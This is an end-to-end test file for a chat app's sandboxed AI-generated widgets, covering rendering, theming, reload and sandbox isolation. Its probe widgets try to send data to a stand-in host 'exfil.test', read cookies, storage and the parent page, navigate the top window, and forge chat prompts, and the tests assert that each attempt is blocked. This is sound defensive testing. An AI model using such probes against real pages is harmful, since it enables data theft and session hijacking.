import { test, expect } from "@tests/e2e/chat/fixtures";
import { ChatVisual } from "@tests/e2e/pages/ChatVisual";
import {
  addMockLlmConversation,
  mockLlmNonce,
  releaseMockLlmGate,
  type MockLlmReply,
} from "@tests/e2e/utils/mockLlm";

// `show_widget` is a direct tool in both modes, so one native call serves
// code mode on and off. CI runs `@code-mode` specs in both.
const SHOW_WIDGET = "show_widget";

const SVG_WIDGET = [
  '<svg viewBox="0 0 400 200" role="img">',
  "<title>Revenue bars</title>",
  '<rect width="400" height="200" fill="var(--color-series-1)"/>',
  '<text x="20" y="100" fill="var(--color-text)">Revenue</text>',
  "</svg>",
].join("");

const CHART_WIDGET = [
  '<div style="height: 240px"><canvas id="chart"></canvas></div>',
  '<p id="library"></p>',
  '<script src="/widget-libs/chart.js"></script>',
  "<script>",
  "new Chart(document.getElementById('chart'), {",
  "  type: 'bar',",
  "  data: { labels: ['A', 'B'], datasets: [{ data: [1, 2] }] },",
  "  options: { responsive: true, maintainAspectRatio: false }",
  "});",
  "document.getElementById('library').textContent = 'Chart.js ' + Chart.version;",
  "</script>",
].join("\n");

const COUNTER_WIDGET = [
  '<p id="count">0</p><p id="mode"></p>',
  "<button onclick=\"var c = document.getElementById('count'); c.textContent = String(Number(c.textContent) + 1)\">Add</button>",
  "<script>",
  "document.getElementById('mode').textContent = onyx.theme.mode;",
  "onyx.onThemeChange(function (theme) {",
  "  document.getElementById('mode').textContent = theme.mode;",
  "});",
  "</script>",
].join("\n");

const PROMPT_TEXT = "Plan a 3-day trip to Lisbon\nBudget: $2,000";
const PROMPT_WIDGET = [
  "<button>Focus</button>",
  `<button onclick="onyx.sendPrompt(${JSON.stringify(PROMPT_TEXT).replace(/"/g, "&quot;")})">Plan it</button>`,
  // Without a click in the frame, this asks for nothing.
  "<script>onyx.sendPrompt('Sent without a click');</script>",
].join("\n");

const EXFIL_HOST = "exfil.test";

// Each probe tries to reach EXFIL_HOST or the chat page; the frame lists the
// outcomes, and `done` once the network probes have settled.
const PROBE_WIDGET = `
<style>
  @font-face { font-family: probe; src: url(https://${EXFIL_HOST}/font.woff2); }
  .probe-font { font-family: probe; }
  .probe-bg { width: 4px; height: 4px; background: url(https://${EXFIL_HOST}/css.png); }
</style>
<link rel="prefetch" href="https://${EXFIL_HOST}/prefetch">
<span class="probe-font">font</span><div class="probe-bg"></div>
<form id="form" method="post" action="https://${EXFIL_HOST}/form"><input name="a" value="b"></form>
<ul id="results"></ul>
<script>
  var pending = 4;
  function report(name, value) {
    var item = document.createElement("li");
    item.id = "probe-" + name;
    item.textContent = name + ": " + value;
    document.getElementById("results").appendChild(item);
  }
  function settled(name, value) {
    report(name, value);
    if (--pending === 0) report("network", "done");
  }
  function attempt(name, action) {
    try { report(name, action()); } catch (error) { report(name, "threw"); }
  }
  attempt("cookie", function () { return typeof document.cookie; });
  attempt("storage", function () { return typeof localStorage.length; });
  attempt("parent", function () { return typeof window.parent.document.title; });
  report("rtc", typeof RTCPeerConnection);
  attempt("open", function () { return String(window.open("https://${EXFIL_HOST}/open")); });
  attempt("top", function () { top.location.href = "https://${EXFIL_HOST}/top"; return "assigned"; });
  attempt("beacon", function () { return String(navigator.sendBeacon("https://${EXFIL_HOST}/beacon", "x")); });
  attempt("form", function () { document.getElementById("form").submit(); return "submitted"; });
  fetch("https://${EXFIL_HOST}/fetch").then(
    function () { settled("fetch", "sent"); },
    function () { settled("fetch", "blocked"); }
  );
  var xhr = new XMLHttpRequest();
  xhr.onload = function () { settled("xhr", "sent"); };
  xhr.onerror = function () { settled("xhr", "blocked"); };
  try { xhr.open("GET", "https://${EXFIL_HOST}/xhr"); xhr.send(); } catch (error) { settled("xhr", "threw"); }
  try {
    var socket = new WebSocket("wss://${EXFIL_HOST}/socket");
    socket.onopen = function () { settled("socket", "open"); };
    socket.onerror = function () { settled("socket", "blocked"); };
  } catch (error) { settled("socket", "threw"); }
  var image = new Image();
  image.onload = function () { settled("image", "loaded"); };
  image.onerror = function () { settled("image", "blocked"); };
  image.src = "https://${EXFIL_HOST}/image.png";
</script>`;

const NAVIGATING_WIDGET =
  "<p>Leaving</p><script>setTimeout(function () { location.href = 'https://exfil.test/away'; }, 100);</script>";

const visualTest = test.extend<{ sessionId: string }>({
  sessionId: async ({ api }, use) => {
    const sessionId = await api.createChatSession("Visuals");
    try {
      await use(sessionId);
    } finally {
      await api.deleteChatSession(sessionId);
    }
  },
});

/** Scripts a turn that draws one visual, then sends the question for it. */
async function askForVisual(
  chatPage: {
    inputBar: { fill(text: string): Promise<void>; send(): Promise<void> };
  },
  title: string,
  widgetCode: string,
  { pause }: { pause?: string } = {}
): Promise<void> {
  const nonce = mockLlmNonce();
  const callId = `call-${nonce}`;
  const call: MockLlmReply = {
    tool_calls: [
      {
        id: callId,
        name: SHOW_WIDGET,
        arguments: { title, widget_code: widgetCode },
      },
    ],
    conditions: { offers: [SHOW_WIDGET] },
    ...(pause && { pause_after_first_chunk: pause }),
  };
  await addMockLlmConversation({
    name: nonce,
    conditions: { prompt_contains: [nonce] },
    replies: [
      call,
      { text: "Here it is.", conditions: { has_results_for: [callId] } },
    ],
  });
  await chatPage.inputBar.fill(`Draw it. ${nonce}`);
  await chatPage.inputBar.send();
}

visualTest(
  "an SVG and a Chart.js visual render, fit the column and come back on reload @code-mode",
  async ({ chatPage, page, sessionId }) => {
    await chatPage.goto(sessionId);
    await askForVisual(chatPage, "revenue_bars", SVG_WIDGET);
    const svg = new ChatVisual(chatPage.aiMessage(0));
    await expect(svg.iframe).toBeVisible();
    await expect(svg.frame.locator("svg title")).toHaveText("Revenue bars");
    // A 2:1 drawing across the column.
    await svg.expectSize([200, 600]);
    expect(await svg.download()).toBe("revenue_bars.svg");

    await askForVisual(chatPage, "sales_chart", CHART_WIDGET);
    const chart = new ChatVisual(chatPage.aiMessage(1));
    await expect(chart.frameText("#library")).toHaveText(/^Chart\.js 4\./);
    // The height follows the 240px chart and its caption.
    await chart.expectSize([240, 340]);
    expect(await chart.download()).toBe("sales_chart.html");

    await page.reload();
    await expect(svg.frame.locator("svg title")).toHaveText("Revenue bars");
    await expect(chart.frameText("#library")).toHaveText(/^Chart\.js 4\./);
  }
);

visualTest(
  "a visual shows its progress while the model writes it, then itself @code-mode",
  async ({ chatPage, page, sessionId }) => {
    await chatPage.goto(sessionId);
    const gate = mockLlmNonce();
    await askForVisual(chatPage, "counter", COUNTER_WIDGET, { pause: gate });
    try {
      const visual = new ChatVisual(chatPage.messageRows.last());
      await visual.expectDrawing();
      await visual.showCodeButton.click();
      await expect(visual.code).toContainText("<p id");
      await visual.showVisualButton.click();

      await releaseMockLlmGate(gate);
      await expect(visual.frameText("#count")).toHaveText("0");

      await page.reload();
      await expect(
        new ChatVisual(chatPage.aiMessage(0)).frameText("#count")
      ).toHaveText("0");
    } finally {
      await releaseMockLlmGate(gate);
    }
  }
);

visualTest(
  "a theme switch re-themes a visual without reloading it",
  async ({ chatPage, page, sessionId }) => {
    await ChatVisual.followSystemTheme(page);
    await page.emulateMedia({ colorScheme: "light" });
    await chatPage.goto(sessionId);
    await askForVisual(chatPage, "counter", COUNTER_WIDGET);
    const visual = new ChatVisual(chatPage.aiMessage(0));
    await expect(visual.frameText("#mode")).toHaveText("light");
    await visual.clickInFrame("Add");
    await visual.clickInFrame("Add");
    await expect(visual.frameText("#count")).toHaveText("2");

    await page.emulateMedia({ colorScheme: "dark" });
    await expect(visual.frameText("#mode")).toHaveText("dark");
    // The same document: its state survived.
    await expect(visual.frameText("#count")).toHaveText("2");
  }
);

visualTest(
  "a visual cannot reach the network, the session or the chat page",
  async ({ chatPage, page, sessionId }) => {
    const leaked: string[] = [];
    await page.context().route(
      (url) => url.hostname === EXFIL_HOST,
      async (route) => {
        leaked.push(route.request().url());
        await route.fulfill({ status: 200, body: "" });
      }
    );
    const dialogs: string[] = [];
    page.on("dialog", (dialog) => {
      dialogs.push(dialog.message());
      void dialog.dismiss();
    });
    await chatPage.goto(sessionId);
    await askForVisual(chatPage, "probes", PROBE_WIDGET);
    const visual = new ChatVisual(chatPage.aiMessage(0));

    await expect(visual.frameText("#probe-network")).toHaveText(
      "network: done"
    );
    for (const [probe, outcome] of [
      ["cookie", "threw"],
      ["storage", "threw"],
      ["parent", "threw"],
      ["rtc", "undefined"],
      ["open", "null"],
      ["fetch", "blocked"],
      ["xhr", "blocked"],
      ["socket", "blocked"],
      ["image", "blocked"],
    ]) {
      await expect(visual.frameText(`#probe-${probe}`)).toHaveText(
        `${probe}: ${outcome}`
      );
    }
    expect(leaked).toEqual([]);
    expect(dialogs).toEqual([]);
    await expect(page).toHaveURL(new RegExp(`chatId=${sessionId}`));
  }
);

visualTest(
  "a visual that navigates its frame is replaced by its code",
  async ({ chatPage, page, sessionId }) => {
    await page.context().route(
      (url) => url.hostname === EXFIL_HOST,
      (route) => route.fulfill({ status: 200, body: "<p>away</p>" })
    );
    await chatPage.goto(sessionId);
    await askForVisual(chatPage, "leaving", NAVIGATING_WIDGET);
    const visual = new ChatVisual(chatPage.aiMessage(0));
    await visual.expectNotice("This visual tried to leave its frame");
    await visual.expectReplacedByCode("Leaving");
  }
);

visualTest(
  "a visual's message reaches the chat only through the user's Send",
  async ({ chatPage, page, sessionId }) => {
    const sends: string[] = [];
    page.on("request", (request) => {
      if (
        request.method() === "POST" &&
        request.url().includes("/api/chat/send-chat-message")
      )
        sends.push(request.url());
    });
    await chatPage.goto(sessionId);
    await askForVisual(chatPage, "trip_planner", PROMPT_WIDGET);
    const visual = new ChatVisual(chatPage.aiMessage(0));
    await expect(
      visual.frame.getByRole("button", { name: "Plan it" })
    ).toBeVisible();
    const sentBefore = sends.length;

    // With the user in the frame, forged requests from the page and from
    // another frame show nothing; neither did the visual's own request
    // without a click. An accepted forgery would hold the row's text, and the
    // once-a-second limit would drop the real request below.
    await visual.clickInFrame("Focus");
    await visual.forgePromptFromPage("Forged by the page");
    await visual.forgePromptFromOtherFrame("Forged by a frame");
    await visual.expectNoPrompt();
    await visual.clickInFrame("Plan it");
    await visual.expectPrompt(PROMPT_TEXT);
    expect(sends.length).toBe(sentBefore);

    await visual.send();
    await expect(chatPage.humanMessage(1)).toContainText("Budget: $2,000");
    await expect.poll(() => sends.length).toBe(sentBefore + 1);

    await chatPage.openSharedView();
    const shared = new ChatVisual(page.locator("body"));
    await expect(
      shared.frame.getByRole("button", { name: "Plan it" })
    ).toBeVisible();
    await shared.clickInFrame("Plan it");
    await expect(shared.card).toBeVisible();
    await shared.expectNoPrompt();
  }
);
